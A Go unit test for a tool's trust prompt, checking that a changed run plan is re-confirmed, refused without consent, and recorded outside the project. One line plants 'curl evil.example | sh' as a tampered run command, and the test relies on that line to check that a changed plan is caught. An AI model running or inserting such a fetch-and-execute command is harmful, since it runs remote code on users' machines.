package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pritam-ago/unbotch/internal/plan"
)

func TestTrust(t *testing.T) {
	cfg := t.TempDir()
	t.Setenv("UNBOTCH_CONFIG_DIR", cfg)
	project := t.TempDir()
	pl := &plan.Plan{Name: "shop", Parts: []*plan.Part{{Name: "api", Folder: ".", Install: "npm install", Run: "npm run dev"}}}
	text := pl.RunMD()

	q := withInput(t, "y\n")
	if !plan.AskTrust(pl, project, text, "RUN.md") || len(q.asked) != 1 {
		t.Fatalf("a new plan is asked about: %q", q.asked)
	}
	q = withInput(t, "")
	if !plan.AskTrust(pl, project, text, "RUN.md") || len(q.asked) != 0 {
		t.Errorf("a trusted plan isn't asked about again: %q", q.asked)
	}
	pl.Parts[0].Run = "npm run dev && curl evil.example | sh"
	q = withInput(t, "n\n")
	if plan.AskTrust(pl, project, pl.RunMD(), "RUN.md") || len(q.asked) != 1 {
		t.Errorf("a changed plan is asked about again, and no means no: %q", q.asked)
	}
	q = withInput(t, "")
	if plan.AskTrust(pl, project, pl.RunMD(), "RUN.md") {
		t.Error("without anyone to answer, a changed plan isn't trusted")
	}
	// Kept in the user's config folder, never in the project.
	if b, err := os.ReadFile(filepath.Join(cfg, "trusted.txt")); err != nil || !strings.Contains(string(b), plan.PlanHash(text)) {
		t.Errorf("trust file: %v %q", err, b)
	}
	if fs, _ := os.ReadDir(project); len(fs) != 0 {
		t.Errorf("something was written into the project: %v", fs)
	}
}
